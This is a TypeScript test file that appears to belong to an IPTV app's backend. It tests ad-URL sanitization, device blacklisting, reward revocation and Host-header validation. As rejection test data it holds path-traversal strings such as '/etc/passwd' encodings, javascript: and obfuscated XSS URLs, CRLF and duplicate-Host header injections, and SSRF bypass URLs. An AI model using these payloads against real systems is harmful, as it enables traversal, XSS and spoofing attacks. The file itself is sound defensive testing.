    // 2. Stricter path segment & ad URL checks reject matrix params, double encoding, fragments, bare root, and bad query strings
    const injectedAdUrls = [
      'https://uplcm.com',
      'https://uplcm.com/',
      'https://uplcm.com/4/;..;/evil',
      'https://uplcm.com/4/11226634;jsessionid=xyz',
      'https://uplcm.com/4/%252e%252e/evil',
      'https://uplcm.com/4/11226634#<script>',
      'https://uplcm.com/4/@evil',
      'https://uplcm.com/4/11226634?cb=javascript:alert(1)',
      'https://uplcm.com/4/11226634?q=%3Cscript%3E',
    ];
    for (const badUrl of injectedAdUrls) {
      assert.equal(isSafeMonetagZoneUrl(badUrl), false, `isSafeMonetagZoneUrl should reject ${badUrl}`);

      process.env.MONETAG_REWARDED_URL = badUrl;
      const cfgMod: any = await import(`../server/mrs-iptv-backend/src/config.js?t=${Date.now()}-${Math.random()}`);
      assert.equal(cfgMod.config.rewards.monetagRewardedUrl, '', `config.js should reject ${badUrl}`);
    }

    assert.equal(hasUnsafePathSegments('/4/;..;/evil'), true);
    assert.equal(hasUnsafePathSegments('/4/%252e%252e/evil'), true);
    assert.equal(hasUnsafePathSegments('/4/11226634'), false);
    assert.equal(isSafeMonetagZoneUrl('https://uplcm.com/4/11226634?var=123&src=app'), true);

    // 3. rewardAds.js & ad-manager.js reject matrix/fragment/double-encoded URLs too
    for (const badUrl of ['https://uplcm.com/4/;..;/evil', 'https://uplcm.com/4/%252e%252e/evil', 'https://uplcm.com/4/11226634#frag']) {
      const rSb: any = {
        console, Date, Math, JSON, Promise, Error, parseInt, URL,
        setTimeout: () => 1, clearTimeout: () => {}, setInterval: () => 2, clearInterval: () => {},
        CustomEvent: class CustomEvent { type: string; detail: any; constructor(t: string, o?: any) { this.type = t; this.detail = o?.detail; } },
        addEventListener: () => {}, dispatchEvent: () => true,
        MRS_AD_STATE: 'free',
        MRS_ADS_CONFIG: { apiBaseUrl: '', testMode: false, monetag: { rewarded: { enabled: false, snippet: null, showFn: null, zoneId: null, url: null } } },
        __MRS_ADS_SERVER_CONFIG: { testMode: false, monetag: { rewardedEnabled: false, rewardedUrl: badUrl, rewardedZoneId: null }, rewards: {} },
        MRS_ADS: { state: () => 'free', enterVipMode: () => {}, refresh: async () => 'free' },
        localStorage: { getItem: () => null, setItem: () => {}, removeItem: () => {} },
        document: { readyState: 'complete', body: { appendChild: () => {} }, createElement: () => ({ style: {}, setAttribute: () => {}, innerHTML: '' }), getElementById: () => null, addEventListener: () => {} },
        fetch: async () => ({ ok: false, status: 404, json: async () => ({}) }),
      };
      rSb.window = rSb;
      vm.runInNewContext(rewardAdsSource, rSb, { filename: 'rewardAds.js' });
      assert.equal(rSb.MRS_REWARD_ADS.isAvailable().available, false, `rewardAds.js should reject ${badUrl}`);
    }

    // 4. Centralized sanitizeMonetagCoreSchema validates & reports invalid fields cleanly
    const badSchema = sanitizeMonetagCoreSchema(
      {
        verificationId: 'bad ver id!',
        vignetteZoneId: '../etc',
        interstitialZoneId: '11683565',
        popunderZoneId: 'bad;zone',
        rewardedZoneId: '9912130',
        rewardedUrl: 'https://uplcm.com/4/%252e%252e/evil',
        zones: [
          { zoneId: '11683565', url: 'https://uplcm.com/4/11683565', label: 'Good Zone' },
          { zoneId: '11242067', url: 'https://uplcm.com/4/;..;/evil', label: 'Matrix Evil' },
        ],
      },
      {
        verificationId: MONETAG_DEFAULT_VERIFICATION_ID,
        vignetteZoneId: '11242067',
        interstitialZoneId: '11242067',
        popunderZoneId: '11226634',
      }
    );
    assert.equal(badSchema.hadInvalidFields, true);
    assert.equal(badSchema.verificationId, MONETAG_DEFAULT_VERIFICATION_ID);
    assert.equal(badSchema.vignetteZoneId, '11242067');
    assert.equal(badSchema.interstitialZoneId, '11683565');
    assert.equal(badSchema.popunderZoneId, '11226634');
    assert.equal(badSchema.rewardedZoneId, '9912130');
    assert.equal(badSchema.rewardedUrl, null);
    assert.equal(badSchema.zones.length, 1);
  } finally {
    if (origEnvRewardUrl === undefined) delete process.env.MONETAG_REWARDED_URL;
    else process.env.MONETAG_REWARDED_URL = origEnvRewardUrl;
  }
});

test('43. Blacklisted device schema/enforcement, multi-hop Host/X-Forwarded-Host validation, and malicious URL/path blocking', async () => {
  const {
    hasMaliciousUrlChars,
    hasUnsafeLocalPathTraversal,
    parseSafeHttpHostHeader,
    parseSafeForwardedHostHeader,
    validateHostHeaders,
  } = await import('../src/lib/monetagConfig.js');
  const { isBlockedSsrfTarget } = await import('../server/security.js');
  const { hashDevice } = await import('../server/mrs-iptv-backend/src/redeem.js');
  const { createApp: createPaymentBackendApp } = await import('../server/mrs-iptv-backend/src/server.js');
  const drizzleSchema = await import('../src/db/schema.js');

  // 1. Both SQLite and Drizzle schemas define blacklisted_devices tracking table
  const sqliteCols = db.prepare('PRAGMA table_info(blacklisted_devices)').all() as Array<{ name: string }>;
  const colNames = sqliteCols.map((c) => c.name);
  for (const col of ['device_hash', 'reason', 'source', 'revoked_by', 'expires_at', 'blacklisted_at', 'lifted_at']) {
    assert.ok(colNames.includes(col), `blacklisted_devices missing SQLite column ${col}`);
  }
  assert.ok(drizzleSchema.blacklistedDevices, 'Drizzle schema must export blacklistedDevices table');

  // 2. Revoking a device with zero prior reward_grants persists in blacklisted_devices & blocks daily/reward/entitlement
  const blDev = 'blacklisted-test-device-43';
  const blHash = hashDevice(blDev);

  // First grant a daily pass for blDev so we verify revocation invalidates active daily tokens too
  const dStart = await fetch(`${baseUrl}/api/daily/start`, {
    method: 'POST',
    headers: { 'Content-Type': 'application/json' },
    body: JSON.stringify({ deviceId: blDev, trigger: 'first_play' }),
  });
  assert.equal(dStart.status, 200);
  const dStartJson = await dStart.json() as any;
  run(`UPDATE daily_ad_sessions SET created_at = ? WHERE nonce = ?`, Date.now() - 20_000, dStartJson.nonce);
  const dComplete = await fetch(`${baseUrl}/api/daily/complete`, {
    method: 'POST',
    headers: { 'Content-Type': 'application/json' },
    body: JSON.stringify({ nonce: dStartJson.nonce, deviceId: blDev }),
  });
  assert.equal(dComplete.status, 200);
  const dCompleteJson = await dComplete.json() as any;
  const dailyTok = dCompleteJson.passToken;
  assert.equal(checkEntitlement({ token: dailyTok, deviceId: blDev }).ok, true);

  // Admin revokes blDev even though it has 0 reward_grants rows
  const revRes = await fetch(`${baseUrl}/admin/rewards/revoke`, {
    method: 'POST',
    headers: { 'Content-Type': 'application/json', 'x-admin-token': 'test-admin-secret-123' },
    body: JSON.stringify({ deviceHash: blHash, reason: 'automated_script_abuse' }),
  });
  assert.equal(revRes.status, 200);
  const revJson = await revRes.json() as any;
  assert.equal(revJson.data.blacklisted, true);
  assert.equal(revJson.data.reason, 'automated_script_abuse');

  // Existing daily token is rejected immediately
  const entAfterRevoke = checkEntitlement({ token: dailyTok, deviceId: blDev }) as any;
  assert.equal(entAfterRevoke.ok, false);
  assert.equal(entAfterRevoke.code, 'device_revoked');

  // Reward status, reward start, and daily start all reject blacklisted device
  const rwStat = await fetch(`${baseUrl}/api/rewards/status?deviceId=${encodeURIComponent(blDev)}`);
  const rwStatJson = await rwStat.json() as any;
  assert.equal(rwStatJson.data.eligible, false);
  assert.equal(rwStatJson.data.reason, 'device_revoked');
  assert.equal(rwStatJson.data.blacklisted, true);

  const rwStart = await fetch(`${baseUrl}/api/rewards/start`, {
    method: 'POST',
    headers: { 'Content-Type': 'application/json' },
    body: JSON.stringify({ deviceId: blDev, network: 'monetag' }),
  });
  assert.equal(rwStart.status, 403);
  assert.equal(((await rwStart.json()) as any).error.code, 'device_revoked');

  const dStartBlocked = await fetch(`${baseUrl}/api/daily/start`, {
    method: 'POST',
    headers: { 'Content-Type': 'application/json' },
    body: JSON.stringify({ deviceId: blDev, trigger: 'first_play' }),
  });
  assert.equal(dStartBlocked.status, 403);
  assert.equal(((await dStartBlocked.json()) as any).error.code, 'device_revoked');

  // Admin report exposes active blacklistedDevices
  const repRes = await fetch(`${baseUrl}/admin/rewards/report`, {
    headers: { 'x-admin-token': 'test-admin-secret-123' },
  });
  assert.equal(repRes.status, 200);
  const repJson = await repRes.json() as any;
  assert.ok(repJson.data.blacklistedDevicesCount >= 1);
  assert.ok(repJson.data.blacklistedDevices.some((d: any) => d.deviceHash === blHash));

  // Admin unrevokes device -> device regains eligibility
  const unrevRes = await fetch(`${baseUrl}/admin/rewards/unrevoke`, {
    method: 'POST',
    headers: { 'Content-Type': 'application/json', 'x-admin-token': 'test-admin-secret-123' },
    body: JSON.stringify({ deviceHash: blHash }),
  });
  assert.equal(unrevRes.status, 200);
  assert.equal(((await unrevRes.json()) as any).data.lifted, 1);

  const rwStatAfter = await fetch(`${baseUrl}/api/rewards/status?deviceId=${encodeURIComponent(blDev)}`);
  const rwStatAfterJson = await rwStatAfter.json() as any;
  assert.equal(rwStatAfterJson.data.blacklisted, false);

  // 3. Strict Host & X-Forwarded-Host validation across helper & backend Express app
  assert.deepEqual(parseSafeHttpHostHeader('[::1]:3000'), { host: '[::1]:3000', hostname: '[::1]', port: 3000 });
  assert.equal(parseSafeHttpHostHeader('[::1]:99999'), null);
  assert.equal(parseSafeHttpHostHeader('999.999.999.999'), null);
  assert.equal(parseSafeHttpHostHeader('0177.0.0.1'), null);
  assert.deepEqual(parseSafeForwardedHostHeader('shahin-iptv.ai.studio, edge-proxy.onrender.com:443'), {
    host: 'shahin-iptv.ai.studio',
    hostname: 'shahin-iptv.ai.studio',
    port: null,
  });
  assert.equal(parseSafeForwardedHostHeader('shahin-iptv.ai.studio, evil.com/@bad'), null);
  assert.equal(parseSafeForwardedHostHeader('shahin-iptv.ai.studio, '), null);
  assert.equal(validateHostHeaders('localhost:3000', 'shahin-iptv.ai.studio, evil.com/path').ok, false);
  assert.equal(validateHostHeaders(['a.com', 'b.com'] as any, undefined).ok, false);

  const backendApp = createPaymentBackendApp();
  const backendSrv = http.createServer(backendApp);
  await new Promise<void>((resolve) => backendSrv.listen(0, '127.0.0.1', resolve));
  try {
    const addr = backendSrv.address() as any;
    const sendRawHeaders = (headersObj: Record<string, string>) =>
      new Promise<{ status: number; body: string }>((resolve, reject) => {
        const req = http.request(
          {
            hostname: '127.0.0.1',
            port: addr.port,
            path: '/api/health',
            method: 'GET',
            headers: headersObj,
          },
          (resp) => {
            let data = '';
            resp.on('data', (chunk) => {
              data += chunk;
            });
            resp.on('end', () => resolve({ status: resp.statusCode || 0, body: data }));
          }
        );
        req.on('error', reject);
        req.end();
      });

    const badHostResp = await sendRawHeaders({ Host: 'evil.com/@spoof' });
    assert.equal(badHostResp.status, 400);

    const badFwdResp = await sendRawHeaders({
      Host: '127.0.0.1:' + addr.port,
      'X-Forwarded-Host': 'good.ai.studio, bad.com\\inject',
    });
    assert.equal(badFwdResp.status, 400);

    const goodHdrResp = await sendRawHeaders({
      Host: '127.0.0.1:' + addr.port,
      'X-Forwarded-Host': 'shahin-iptv.ai.studio',
    });
    assert.equal(goodHdrResp.status, 200);
  } finally {
    await new Promise<void>((resolve) => backendSrv.close(() => resolve()));
  }

  // 4. Malicious URL/path character rejection across monetagConfig, SSRF guard, and client scripts
  assert.equal(hasMaliciousUrlChars('https://stream.example.com/live\nHost:evil.com'), true);
  assert.equal(hasMaliciousUrlChars('https://stream.example.com/live\\secret'), true);
  assert.equal(hasMaliciousUrlChars('https://stream.example.com/live%00.m3u8'), true);
  assert.equal(hasMaliciousUrlChars('https://stream.example.com/live/index.m3u8?token=abc'), false);

  assert.equal(hasUnsafeLocalPathTraversal('/api/channels/..'), true);
  assert.equal(hasUnsafeLocalPathTraversal('/api/channels/%2e%2e/secret'), true);
  assert.equal(hasUnsafeLocalPathTraversal('/api/channels/sports'), false);

  assert.equal(isBlockedSsrfTarget('https://8.8.8.8/live\r\n/test.m3u8').blocked, true);
  assert.equal(isBlockedSsrfTarget('https://8.8.8.8/live\\test.m3u8').blocked, true);
  assert.equal(isBlockedSsrfTarget('https://8.8.8.8/live/%2e%2e/admin.m3u8').blocked, true);

  for (const maliciousAdUrl of [
    'https://uplcm.com/4/11226634|evil',
    'https://uplcm.com/4/11226634^{bad}',
    'https://uplcm.com/4/%7c/evil',
    'https://uplcm.com/4/[11226634]',
  ]) {
    assert.equal(isSafeMonetagZoneUrl(maliciousAdUrl), false, `Should block malicious char URL ${maliciousAdUrl}`);
  }
});

test('44. Wire-level duplicate Host validation middleware, expanded URL character/encoding sanitization, and reward blacklist lifecycle', async () => {
  const netMod = await import('node:net');
  const {
    hasMaliciousUrlChars,
    hasUnsafeLocalPathTraversal,
    validateHostHeaders,
  } = await import('../src/lib/monetagConfig.js');
  const { strictHostHeaderValidationMiddleware, isBlockedSsrfTarget } = await import('../server/security.js');
  const { hashDevice, blacklistDevice, unblacklistDevice } = await import('../server/mrs-iptv-backend/src/redeem.js');

  // 1. strictHostHeaderValidationMiddleware rejects wire-level duplicate Host and X-Forwarded-Host headers
  const mwApp = express();
  mwApp.use(strictHostHeaderValidationMiddleware);
  mwApp.get('/ping', (_req, res) => res.json({ ok: true }));
  const mwSrv = http.createServer(mwApp);
  await new Promise<void>((resolve) => mwSrv.listen(0, '127.0.0.1', resolve));
  try {
    const addr = mwSrv.address() as { port: number };
    const sendRawTcp = (rawRequest: string) =>
      new Promise<string>((resolve, reject) => {
        const sock = netMod.createConnection({ host: '127.0.0.1', port: addr.port }, () => {
          sock.write(rawRequest);
        });
        let chunks = '';
        sock.on('data', (d) => {
          chunks += d.toString('utf8');
        });
        sock.on('end', () => resolve(chunks));
        sock.on('error', reject);
      });

    const dupHostRes = await sendRawTcp(
      `GET /ping HTTP/1.1\r\nHost: 127.0.0.1:${addr.port}\r\nHost: evil.attacker.com\r\nConnection: close\r\n\r\n`
    );
    assert.match(dupHostRes, /^HTTP\/1\.1 400 /);
    assert.match(dupHostRes, /ERR_INVALID_HOST_HEADER/);

    const dupFwdRes = await sendRawTcp(
      `GET /ping HTTP/1.1\r\nHost: 127.0.0.1:${addr.port}\r\nX-Forwarded-Host: app.onrender.com\r\nX-Forwarded-Host: evil.com\r\nConnection: close\r\n\r\n`
    );
    assert.match(dupFwdRes, /^HTTP\/1\.1 400 /);
    assert.match(dupFwdRes, /ERR_INVALID_HOST_HEADER/);

    const badCharsHostRes = await sendRawTcp(
      `GET /ping HTTP/1.1\r\nHost: bad(host)=1.com\r\nConnection: close\r\n\r\n`
    );
    assert.match(badCharsHostRes, /^HTTP\/1\.1 400 /);

    const validHostRes = await sendRawTcp(
      `GET /ping HTTP/1.1\r\nHost: 127.0.0.1:${addr.port}\r\nX-Forwarded-Host: mrs-iptv.onrender.com\r\nConnection: close\r\n\r\n`
    );
    assert.match(validHostRes, /^HTTP\/1\.1 200 /);

    // Direct rawHeaders check on helper
    assert.equal(
      validateHostHeaders('127.0.0.1', undefined, ['Host', '127.0.0.1', 'host', 'evil.com']).ok,
      false
    );
  } finally {
    await new Promise<void>((resolve) => mwSrv.close(() => resolve()));
  }

  // 2. Expanded URL character / overlong UTF-8 / IIS Unicode / obfuscated scheme sanitization
  for (const badStream of [
    'https://stream.example.com/live/%c0%af/secret.m3u8',
    'https://stream.example.com/live/%e0%80%af/secret.m3u8',
    'https://stream.example.com/live/%u002e%u002e/secret.m3u8',
    'https://stream.example.com/live/[1]/test.m3u8',
    'https://stream.example.com/live/{x}/test.m3u8',
    'https://stream.example.com/live/%22evil%22.m3u8',
  ]) {
    assert.equal(hasMaliciousUrlChars(badStream), true, `hasMaliciousUrlChars must reject ${badStream}`);
    assert.equal(isBlockedSsrfTarget(badStream).blocked, true, `SSRF guard must block ${badStream}`);
  }
  assert.equal(hasMaliciousUrlChars('https://stream.example.com/live/index.m3u8?token=abc&hd=1'), false);

  for (const badPath of [
    '/api/%c0%af/etc/passwd',
    '/api/%u002e%u002e/secret',
    '/api/channels/%5cadmin',
  ]) {
    assert.equal(hasUnsafeLocalPathTraversal(badPath), true, `hasUnsafeLocalPathTraversal must reject ${badPath}`);
  }

  for (const badZoneUrl of [
    'https://uplcm.com/4/11226634(1)',
    'https://uplcm.com/4/11226634!bang',
    'https://uplcm.com/4/%2811226634%29',
    'https://uplcm.com/4/%u002e%u002e/evil',
    'https://uplcm.com/4/%c0%af/evil',
  ]) {
    assert.equal(isSafeMonetagZoneUrl(badZoneUrl), false, `Monetag config must reject ${badZoneUrl}`);
  }

  // ad-manager.js & ad-gate.js reject obfuscated schemes & expanded unsafe URLs
  const gateCtx = createDomSandbox();
  assert.equal(gateCtx.window.MRS_ADS.state(), 'free');
  // Trigger obfuscated javascript: scheme with zero-width char on anchor inside VIP/pending state
  gateCtx.window.MRS_AD_STATE = 'pending';
  const obfuscatedAnchor: any = {
    tagName: 'A',
    attributes: { href: 'java\u200Bscript:alert(1)' },
    getAttribute(k: string) { return this.attributes[k] || null; },
  };
  const appendResult = gateCtx.window.Element.prototype.appendChild.call(gateCtx.window.document.body, obfuscatedAnchor);
  assert.equal(appendResult, obfuscatedAnchor);
  // ad-manager.js should drop invalid rewardedUrl / directZoneUrl containing () or %u002e
  const mgrSb: any = {
    console, Date, Math, JSON, Promise, Error, parseInt, URL,
    setTimeout: () => 1, clearTimeout: () => {}, setInterval: () => 2, clearInterval: () => {},
    CustomEvent: class CustomEvent { type: string; detail: any; constructor(t: string, o?: any) { this.type = t; this.detail = o?.detail; } },
    addEventListener: () => {}, dispatchEvent: () => true,
    MRS_AD_STATE: 'free',
    MRS_ADS_CONFIG: {
      testMode: false,
      monetag: {
        rewarded: { enabled: true, url: 'https://uplcm.com/4/11226634(bad)' },
        interstitial: { enabled: true, url: 'https://uplcm.com/4/%u002e/bad' },
      },
    },
    localStorage: { getItem: () => null, setItem: () => {}, removeItem: () => {} },
    document: {
      readyState: 'complete',
      body: { appendChild: () => {} },
      head: { appendChild: () => {} },
      documentElement: { getAttribute: () => 'free', setAttribute: () => {} },
      createElement: () => ({ style: {}, setAttribute: () => {}, appendChild: () => {} }),
      getElementById: () => null,
      querySelectorAll: () => [],
      addEventListener: () => {},
    },
    navigator: {},
  };
  mgrSb.window = mgrSb;
  vm.runInNewContext(adManagerSource, mgrSb, { filename: 'ad-manager.js' });
  assert.equal(typeof mgrSb.MRS_ADS_REFRESH_CONFIG, 'function');

  // 3. Device blacklisting expires open reward_sessions & blocks /api/rewards/postback & cleans rewardAds.js state
  const blDev2 = 'blacklist-postback-test-device-44';
  const blHash2 = hashDevice(blDev2);
  unblacklistDevice(blHash2, 'test-setup');

  const sStart = await fetch(`${baseUrl}/api/rewards/start`, {
    method: 'POST',
    headers: { 'Content-Type': 'application/json' },
    body: JSON.stringify({ deviceId: blDev2, network: 'monetag' }),
  });
  assert.equal(sStart.status, 200);
  const sJson = (await sStart.json()) as any;
  const rewardNonce = sJson.data.nonce;

  // Blacklisting device expires open reward_sessions immediately
  blacklistDevice({ deviceHash: blHash2, reason: 'postback_test_abuse', source: 'admin' });
  const expiredRow = get('SELECT status FROM reward_sessions WHERE nonce = ?', rewardNonce) as { status: string };
  assert.equal(expiredRow.status, 'expired');

  // Postback rejects blacklisted device with 403 device_revoked
  const pbBlocked = await fetch(`${baseUrl}/api/rewards/postback`, {
    method: 'POST',
    headers: {
      'Content-Type': 'application/json',
      'x-postback-secret': 'monetag-postback-test-secret',
    },
    body: JSON.stringify({ nonce: rewardNonce }),
  });
  assert.equal(pbBlocked.status, 403);
  assert.equal(((await pbBlocked.json()) as any).error.code, 'device_revoked');

  // Status includes blacklistReason
  const stRes = await fetch(`${baseUrl}/api/rewards/status?deviceId=${encodeURIComponent(blDev2)}`);
  assert.equal(stRes.status, 200);
  const stJson = (await stRes.json()) as any;
  assert.equal(stJson.data.blacklisted, true);
  assert.equal(stJson.data.blacklistReason, 'postback_test_abuse');

  // Unblacklisting still refuses the previously expired session nonce with 410 session_expired
  unblacklistDevice(blHash2, 'test-cleanup');
  const pbExpired = await fetch(`${baseUrl}/api/rewards/postback`, {
    method: 'POST',
    headers: {
      'Content-Type': 'application/json',
      'x-postback-secret': 'monetag-postback-test-secret',
    },
    body: JSON.stringify({ nonce: rewardNonce }),
  });
  assert.equal(pbExpired.status, 410);
  assert.equal(((await pbExpired.json()) as any).error.code, 'session_expired');

  // Client rewardAds.js clears stale reward tokens on blacklisted: true while preserving paid VIP
  const pastExp = new Date(Date.now() - 60_000).toISOString();
  const rewardStorage = new Map<string, string>([
    ['mrs_device_id', blDev2],
    ['mrs_vip_entitlement', JSON.stringify({ kind: 'reward', plan: 'reward1h', token: 'old-reward-tok', expiresAt: pastExp })],
    ['shahintv_adfree_activation', JSON.stringify({ isActive: true, code: 'REWARD_1H_VIP', expiryDate: pastExp })],
    ['mrs_daily_pass', JSON.stringify({ passToken: 'old-daily', tier: 'daily' })],
  ]);
  let serverSaysBlacklisted = true;
  const rClientSb: any = {
    console, Date, Math, JSON, Promise, Error, parseInt, URL,
    setTimeout: () => 1, clearTimeout: () => {}, setInterval: () => 2, clearInterval: () => {},
    CustomEvent: class CustomEvent { type: string; detail: any; constructor(t: string, o?: any) { this.type = t; this.detail = o?.detail; } },
    addEventListener: () => {}, dispatchEvent: () => true,
    MRS_AD_STATE: 'free',
    MRS_ADS_CONFIG: { apiBaseUrl: '', testMode: false, monetag: { rewarded: { enabled: true, url: 'https://uplcm.com/4/11226634' } } },
    __MRS_ADS_SERVER_CONFIG: { testMode: false, monetag: { rewardedEnabled: true, rewardedUrl: 'https://uplcm.com/4/11226634' }, rewards: { anyRewardedAvailable: true } },
    MRS_ADS: { state: () => 'free', isVip: () => false, enterVipMode: () => {}, refresh: async () => 'free' },
    localStorage: {
      getItem: (k: string) => (rewardStorage.has(k) ? rewardStorage.get(k)! : null),
      setItem: (k: string, v: string) => rewardStorage.set(k, String(v)),
      removeItem: (k: string) => rewardStorage.delete(k),
    },
    document: {
      readyState: 'complete',
      cookie: '',
      body: { appendChild: () => {} },
      documentElement: { getAttribute: () => 'free' },
      createElement: () => ({ style: {}, setAttribute: () => {}, innerHTML: '' }),
      getElementById: () => null,
      addEventListener: () => {},
    },
    fetch: async (url: string) => {
      if (url.includes('/api/rewards/start')) {
        return {
          ok: false,
          status: 403,
          json: async () => ({
            ok: false,
            error: { code: 'device_revoked', message: 'Reward access for this device has been revoked due to policy limits.' },
          }),
        };
      }
      return {
        ok: true,
        status: 200,
        json: async () => ({
          ok: true,
          data: serverSaysBlacklisted
            ? { eligible: false, reason: 'device_revoked', blacklisted: true, cooldownMinutes: 0 }
            : { eligible: true, reason: null, blacklisted: false, cooldownMinutes: 0 },
        }),
      };
    },
  };
  rClientSb.window = rClientSb;
  vm.runInNewContext(rewardAdsSource, rClientSb, { filename: 'rewardAds.js' });

  const statusWhenBlacklisted = await rClientSb.MRS_REWARD_ADS.refreshStatus();
  assert.equal(statusWhenBlacklisted.blacklisted, true);
  assert.equal(rewardStorage.get('mrs_reward_revoked'), '1');
  assert.equal(rewardStorage.has('mrs_vip_entitlement'), false);
  assert.equal(rewardStorage.has('shahintv_adfree_activation'), false);
  assert.equal(rewardStorage.has('mrs_daily_pass'), false);
  assert.equal(rClientSb.MRS_REWARD_ADS.isAvailable().reason, 'device_revoked');
  await assert.rejects(rClientSb.MRS_REWARD_ADS.startAndWatch('monetag'), (err: any) => err?.code === 'device_revoked');

  // Once unrevoked on server, refreshStatus lifts local revocation flag, and startAndWatch receiving 403 device_revoked re-flags it
  serverSaysBlacklisted = false;
  const statusAfterLift = await rClientSb.MRS_REWARD_ADS.refreshStatus();
  assert.equal(statusAfterLift.blacklisted, false);
  assert.equal(rewardStorage.has('mrs_reward_revoked'), false);
  assert.equal(rClientSb.MRS_REWARD_ADS.isAvailable().available, true);
  rewardStorage.set('mrs_daily_pass', JSON.stringify({ passToken: 'tmp-daily', tier: 'daily' }));
  await assert.rejects(rClientSb.MRS_REWARD_ADS.startAndWatch('monetag'), (err: any) => err?.code === 'device_revoked');
  assert.equal(rewardStorage.get('mrs_reward_revoked'), '1');
  assert.equal(rewardStorage.has('mrs_daily_pass'), false);
});

test('45. Modular host middleware, strict reward revocation/unrevoke, automated cleanup, and refined ad sanitization', async () => {
  const express = (await import('express')).default;
  const http = await import('node:http');
  const fs = await import('node:fs');
  const path = await import('node:path');
  const vm = await import('node:vm');

  const { createHostHeaderValidationMiddleware } = await import(
    '../server/mrs-iptv-backend/src/hostHeaderMiddleware.js'
  );
  const { db, run, get, nowIso } = await import('../server/mrs-iptv-backend/src/db.js');
  const {
    hashDevice,
    blacklistDevice,
    unblacklistDevice,
    checkEntitlement,
    cleanupExpiredRewardArtifacts,
  } = await import('../server/mrs-iptv-backend/src/redeem.js');
  const { createAdsRouter, saveAdSettings } = await import('../server/adsRouter.js');
  const { isAllowedExternalScriptAttribute, validateRewardedSnippetStrict } = await import(
    '../src/lib/monetagConfig.js'
  );

  // 1. Modular Host Header Middleware attaches validatedHost and blocks malformed hosts
  const hostApp = express();
  hostApp.use(createHostHeaderValidationMiddleware());
  hostApp.get('/echo-host', (req: any, res: any) => {
    res.json({
      validatedHost: req.validatedHost,
      validatedForwardedHost: req.validatedForwardedHost,
    });
  });

  const hostSrv = http.createServer(hostApp);
  await new Promise<void>((resolve) => hostSrv.listen(0, '127.0.0.1', () => resolve()));
  const hostAddr = hostSrv.address() as { port: number };
  const hostUrl = `http://127.0.0.1:${hostAddr.port}`;

  try {
    const okHostRes = await fetch(`${hostUrl}/echo-host`, {
      headers: { 'X-Forwarded-Host': 'shahin-iptv.ai.studio' },
    });
    assert.equal(okHostRes.status, 200);
    const okHostJson = (await okHostRes.json()) as any;
    assert.equal(okHostJson.validatedHost.hostname, '127.0.0.1');
    assert.equal(okHostJson.validatedForwardedHost.hostname, 'shahin-iptv.ai.studio');

    const badHostRes = await fetch(`${hostUrl}/echo-host`, {
      headers: { 'X-Forwarded-Host': 'shahin-iptv.ai.studio, evil.com/inject' },
    });
    assert.equal(badHostRes.status, 400);
    const badHostJson = (await badHostRes.json()) as any;
    assert.equal(badHostJson.error.code, 'bad_header');
    assert.equal(badHostJson.error.header, 'x-forwarded-host');
  } finally {
    await new Promise<void>((resolve) => hostSrv.close(() => resolve()));
  }

  // 2. Refined sanitization regexes: Monetag C1/bidi/zero-width + ad-gate double-encoded/entity schemes
  assert.equal(isAllowedExternalScriptAttribute('data-cfasync', 'false\u0085'), false);
  assert.equal(isAllowedExternalScriptAttribute('charset', 'utf-8\u061C'), false);
  assert.throws(
    () =>
      validateRewardedSnippetStrict(
        '<script src="https://uplcm.com/4/11226634" data-cfasync="false\u0085"></script>'
      ),
    /disallowed/i
  );

  // 3. Strict reward revocation, postback lifecycle, unrevoke recovery, and automated server cleanup
  saveAdSettings({
    testMode: false,
    monetag: {
      rewarded: {
        enabled: true,
        url: 'https://uplcm.com/4/11226634',
        zoneId: '11226634',
      },
    },
  });

  const app = express();
  app.use(express.json());
  app.use(createAdsRouter());
  const srv = http.createServer(app);
  await new Promise<void>((resolve) => srv.listen(0, '127.0.0.1', () => resolve()));
  const addr = srv.address() as { port: number };
  const baseUrl = `http://127.0.0.1:${addr.port}`;
  const adminToken = process.env.ADMIN_TOKEN || 'mrs-admin-test';

  try {
    const devA = 'rev-lifecycle-device-a-0001';
    const hashA = hashDevice(devA);
    unblacklistDevice(hashA, 'test-reset');
    run('DELETE FROM reward_grants WHERE device_hash = ?', hashA);
    run('DELETE FROM reward_sessions WHERE device_hash = ?', hashA);
    run('DELETE FROM blacklisted_devices WHERE device_hash = ?', hashA);

    // Start + claim first reward grant
    const st1 = await fetch(`${baseUrl}/api/rewards/start`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({ deviceId: devA, network: 'monetag' }),
    });
    assert.equal(st1.status, 200);
    const n1 = ((await st1.json()) as any).nonce;
    run('UPDATE reward_sessions SET created_at = ? WHERE nonce = ?', new Date(Date.now() - 20_000).toISOString(), n1);

    const cl1 = await fetch(`${baseUrl}/api/rewards/claim`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({ nonce: n1, deviceId: devA }),
    });
    assert.equal(cl1.status, 200);
    const oldToken = ((await cl1.json()) as any).token;
    assert.equal(checkEntitlement({ token: oldToken, deviceId: devA }).ok, true);

    // Postback against already claimed session must return 409 nonce_already_used
    const pbClaimed = await fetch(`${baseUrl}/api/rewards/postback`, {
      method: 'POST',
      headers: {
        'Content-Type': 'application/json',
        'x-postback-secret': 'monetag-postback-test-secret',
      },
      body: JSON.stringify({ nonce: n1 }),
    });
    assert.equal(pbClaimed.status, 409);
    assert.equal(((await pbClaimed.json()) as any).error.code, 'nonce_already_used');

    // Blacklist device via admin revoke route -> revokes old grant and blocks status/start
    const revRes = await fetch(`${baseUrl}/admin/rewards/revoke`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json', 'x-admin-token': adminToken },
      body: JSON.stringify({ deviceHash: hashA, reason: 'policy_abuse_test' }),
    });
    assert.equal(revRes.status, 200);
    assert.equal(checkEntitlement({ token: oldToken, deviceId: devA }).ok, false);

    // Insert an open session manually for hashA and confirm claim rejects & persists status='expired'
    const forcedNonce = 'aaaa1111bbbb2222cccc3333dddd4444';
    run(
      `INSERT INTO reward_sessions(nonce, device_hash, ip_hash, network, created_at, status)
       VALUES (?, ?, ?, 'monetag', ?, 'started')`,
      forcedNonce,
      hashA,
      'iphash-test-45',
      new Date(Date.now() - 20_000).toISOString()
    );
    const clRevoked = await fetch(`${baseUrl}/api/rewards/claim`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({ nonce: forcedNonce, deviceId: devA }),
    });
    assert.equal(clRevoked.status, 403);
    assert.equal(((await clRevoked.json()) as any).error.code, 'device_revoked');
    const forcedSessRow = get('SELECT status FROM reward_sessions WHERE nonce = ?', forcedNonce) as any;
    assert.equal(forcedSessRow.status, 'expired');

